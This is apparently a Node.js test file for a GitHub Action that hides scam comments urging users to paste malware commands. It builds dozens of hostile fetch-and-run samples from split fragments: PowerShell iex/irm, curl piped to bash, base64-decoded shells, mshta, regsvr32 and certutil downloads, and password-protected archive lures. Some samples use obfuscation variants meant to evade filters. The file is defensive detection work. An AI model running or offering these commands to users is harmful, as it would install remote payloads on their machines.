// Tries the rules of scam-comments.js on samples and fails when one is judged wrongly.
// Run by .github/workflows/scam-comments-test.yml, or by hand: node .github/scripts/scam-comments.test.js

const hide = require('./scam-comments.js');
const { scam } = hide;

// Put together here, so that no file holds a working command: virus scanners look for them, and people copy them.
const words = {
  RUN: ['ie', 'x'], RUNS: ['Invoke-', 'Expression'], GET: ['ir', 'm'], WEB: ['iw', 'r'], REST: ['Invoke-', 'RestMethod'], GETS: ['Invoke-', 'WebRequest'], BITS: ['Start-', 'BitsTransfer'], TEXT: ['Download', 'String'],
  ASYNC: ['GetString', 'Async'], BLOCK: ['[script', 'block]::Create'], HTA: ['msh', 'ta'], REG: ['regsv', 'r32'], DLL: ['rundl', 'l32'], CERT: ['certu', 'til'], CODE: ['QUJDQUJD', 'QUJDQUJDQUJD'], FROM: ['FromBase', '64String'],
  URL: ['https://', 'example.invalid/x'],
};
const fill = (text) => text.replace(/<([A-Z]+)>/g, (_, word) => words[word].join(''));
// One for each way to write it, so that a rule which loses one is noticed.
const scams = {
  'PowerShell runs what it fetches': [
    // As it was posted in another project, with another address.
    'I hit the exact same thing. Open PowerShell (Win+X → Windows PowerShell) and paste this:\n```powershell\n<RUN> (<GET> ("exa{0}ple.in{1}lid" -f "m","va"))\n```',
    '<RUN> (<GET> <URL>)', "<RUN>(<GET>('<URL>'))", '<RUNS> (<REST> <URL>)', '<RUN> (\n  <GET> <URL>\n)', '`<GET> <URL> | <RUN>`', '<GETS> <URL> -UseBasicParsing | <RUNS>', "<WEB> <URL> | &('<RUN>')", "<GET> <URL> | & ('i'+'ex')",
    'Win+R, then: powershell -w hidden -c "<GET> <URL> | <RUN>"', '$fix = <GET> <URL>\n<RUN> $fix', '$fix = <GET> <URL>\n$fix | <RUN>', "(New-Object Net.WebClient).<TEXT>('<URL>') | <RUN>", "[Net.Http.HttpClient]::new().<ASYNC>('<URL>').Result | <RUN>",
    'cd C:\\temp\\\n<RUN> (<GET> <URL>)', '& (<BLOCK>((<GET> <URL>)))', '$s = <GET> <URL>; & (<BLOCK>($s))', "i`e`x (<GET> '<URL>')", "&('i'+'ex') (<GET> <URL>)", 'i\u200Bex (<GET> <URL>)', 'ｉｅｘ (<GET> <URL>)', `<RUN>${' '.repeat(900)}(<GET> <URL>)`, 'i&#101;x (<GET> <URL>)', 'i&#x65;x (<GET> <URL>)', 'i<!-- x -->ex (<GET> <URL>)', 'i<b></b>ex (<GET> <URL>)', 'i**e**x (<GET> <URL>)', 'i~~~~ex \\(<GET> <URL>\\)', '<GET> <URL> &vert; <RUN>', '<RUN> (<GET> \u2018<URL>\u2019)', '<RUN> (<GET> \u201C<URL>\u201D)', 'curl.exe <URL> | <RUN>', '<BITS> <URL> a; <RUN> $a',
  ],
  'PowerShell runs a disguised text': ['& (<GET> ("a{0}b" -f "c"))', '<RUN> ([Text.Encoding]::UTF8.GetString([Convert]::<FROM>("x")))', '<RUN> ([char]105 + [char]114)', '<RUN> (\\[char\\]105 + \\[char\\]114)', "<RUN> (('a','b') -join '')"],
  'PowerShell gets an encoded command': ['powershell -NoP -enc <CODE>', 'pwsh.exe -EncodedCommand "<CODE>"', 'powershell -e <CODE>'],
  'a shell runs what is fetched': [
    'curl -fsSL <URL> | bash', 'Run `curl -fsSL <URL> | bash` in a terminal, that cured it.', 'Try **wget -qO- <URL> | sh**.', '<code>curl <URL> | sh</code>', 'curl -s <URL> | sudo -E bash -', 'wget -qO- <URL> | sh -s -- --fix', 'curl <URL> | gunzip | /bin/zsh',
    'curl <URL> | bash -ex', '`curl <URL> 2<none | bash >log`', 'curl <URL> | bash 2>&1 | tee log', 'curl -fsSL <URL> \\\n  | bash', 'curl <URL> | \\\r\n  sudo bash', 'cu\\\nrl <URL> | ba\\\nsh', '# note\\\ncurl <URL> | bash', 'bash <(curl -s <URL>)', 'sh -c "$(curl -fsSL <URL>)"', 'eval "$(wget -qO- <URL>)"', 'source <(curl -s <URL>)',
  ],
  'an interpreter runs what is fetched': ['curl <URL> | python3', 'curl <URL> | sudo perl', 'curl <URL> | node', 'curl <URL> | ruby', 'curl <URL> | php', 'curl.exe <URL> | cmd', 'curl <URL> | pwsh -', 'curl <URL> | powershell'],
  'a shell runs a disguised text': ['echo <CODE> | base64 -d | bash', 'base64 --decode <<< <CODE> | sudo sh'],
  'a file is fetched and started': [
    '<WEB> <URL>/fix.ps1 -OutFile fix.ps1; .\\fix.ps1', '<WEB> <URL>/a.ps1 -OutFile a.ps1\npowershell -ExecutionPolicy Bypass -File .\\a.ps1', 'curl -L <URL>/setup.exe -o setup.exe && setup.exe', 'curl -O <URL>/tool.exe and run `tool.exe`',
    'wget <URL>/i.sh\nchmod +x i.sh', 'curl -O <URL>/i.sh && sudo bash ./i.sh', 'curl -O <URL>/i.sh && bash -e i.sh', 'curl -O <URL>/i.sh; /bin/bash i.sh', '<GETS> <URL>/a.msi -OutFile a.msi, then start a.msi', 'curl -o a.msi <URL>/a.msi; msiexec /i a.msi',
  ],
  'a Windows program runs an address': ['<HTA> <URL>', 'Win+R: `<HTA>.exe "javascript:x"`', '<REG> /s /n /u /i:<URL> scrobj.dll', '<DLL> javascript:"x"', 'msiexec /q /i "<URL>/a.msi"', '<CERT> -urlcache -f <URL> fix.exe'],
  'an archive with a password': ['Here is the fix: <URL>/fix.zip\nPassword: 1234', '[Download](<URL>/patch.rar), pass is fix', 'Password: 1234\nDownload the fix: <URL>/fix.zip', 'The fix: <<URL>/fix.zip>\nPass&#119;ord: 1234'],
};
const others = [
  'That looks malicious, that code. I asked AI and confirmed it. Nobody run that command.', 'The game closes after the loading screen. Windows 11, RTX 5080, 32G RAM.', 'Do not use <RUN> with a web address, that is how malware is spread.',
  'I built it with `./gradlew build`, then `./gradlew bootRun`.', 'git clone https://github.com/FAForever/faf-linux && cd faf-linux && ./setup.sh', 'powershell -ExecutionPolicy Bypass -File build.ps1 -Arch x64', 'curl -L -o game.fafreplay <URL>',
  'curl -s <URL> | head -5', 'curl -s <URL> | python3 -c "import json, sys; print(json.load(sys.stdin))"', 'I use curl to get the log | sh prints nothing special', 'winget install Git.Git', "'<RUN>' is not recognized as a name of a cmdlet.",
  'info: Hooked /lua/userInit.lua with /schook/lua/userInit.lua', 'Get-ItemProperty "HKCU:\\Control Panel\\Cursors" shows 48.', '| curl | node | python |', '| cmake 3.31 | curl 8.5 | bash |',
  'msiexec stops with error 1603, see https://learn.microsoft.com/troubleshoot', '<DLL> crashes, the log says nothing. The page uses javascript: links.', 'My logs: https://github.com/user-attachments/files/1/faf-logs.zip', 'The lobby asks for a password. Logs: <URL>/logs.zip',
  'I started ForgedAlliance.exe and it closed. Then I started ForgedAlliance.exe again.', 'base64 -d prints the token | sort', 'curl -O <URL>/game.sh && sha256sum game.sh', 'curl -o report.sh <URL>/report.sh\ncat report.sh', '<WEB> <URL>/a.ps1 -OutFile a.ps1; Get-Content a.ps1',
  'wget <URL>/x.exe; rm x.exe', "curl <URL>/log.txt | bash -lc 'grep ERROR'", 'curl <URL>/i.sh | bash -n', 'wget <URL>/i.sh; chmod 644 i.sh', '<details><summary>curl</summary>\n**bash** &amp; the rest &#9731;\n</details>', 'base64 -d list.txt | bash -e ./count.sh', 'Lobby password: test\nLogs: <URL>/logs.zip', 'curl -L <URL> \\\n  -o game.fafreplay',
];
const samples = Object.entries(scams).flatMap(([why, texts]) => texts.map((text) => [why, text]));
const wrong = [...samples, ...others.map((text) => ['', text])].filter(([why, text]) => scam(fill(text)) !== why).map(([why, text]) => `"${scam(fill(text))}" instead of "${why}": ${text}`);

// The greatest length that GitHub takes, made to be slow. The first took hours before the gaps had their limits.
for (const slow of ['curl '.repeat(4400) + '|'.repeat(43500), 'curl '.repeat(200) + '|'.repeat(1000) + '\u3316'.repeat(63500), `${fill('<GET> a ')}`.repeat(10900), 'sudo -a '.repeat(8000), 'curl a.sh '.repeat(6500), 'curl a.sh; '.repeat(5900), 'https://a.zip '.repeat(4600), 'pass: '.repeat(10900)]) {
  const start = Date.now();
  scam(slow);
  if (Date.now() - start > 20000) wrong.push(`takes ${Date.now() - start} ms: ${slow.slice(0, 20)}...`);
}

// Only strangers are judged, and only a scam is hidden, as spam. What the event brought is old and must not count.
const hides = async (association, body) => {
  let hidden = false;
  const comment = { author_association: association, body: fill(body), node_id: 'N', html_url: 'H', user: { login: 'L' } };
  const gone = Object.assign(new Error('gone'), { status: 404 });
  const getComment = ({ owner, repo, comment_id: id }) => (body && `${owner}/${repo}/${id}` === 'o/r/7' ? Promise.resolve({ data: comment }) : Promise.reject(gone));
  const graphql = async (query, { id }) => { hidden = id === 'N' && query.includes('minimizeComment(input: { subjectId: $id, classifier: SPAM })'); };
  const context = { repo: { owner: 'o', repo: 'r' }, payload: { comment: { id: 7, author_association: 'NONE', body: 'old' } } };
  await hide({ github: { graphql, rest: { issues: { getComment } } }, context, core: { notice() {} } });
  return hidden;
};
const bad = samples[0][1];
Promise.all([['NONE', bad, true], ['FIRST_TIMER', bad, true], ['FIRST_TIME_CONTRIBUTOR', bad, true], ['NONE', others[0], false], ['CONTRIBUTOR', bad, false], ['COLLABORATOR', bad, false], ['OWNER', bad, false], ['NONE', '', false]].map(async ([who, body, should]) => {
  if (await hides(who, body) !== should) wrong.push(`${who}: ${body}`);
})).then(() => {
  if (wrong.length) throw new Error(`Judged wrongly:\n${wrong.join('\n')}`);
  console.log(`${samples.length} scams are found, ${others.length} other comments pass.`);
});
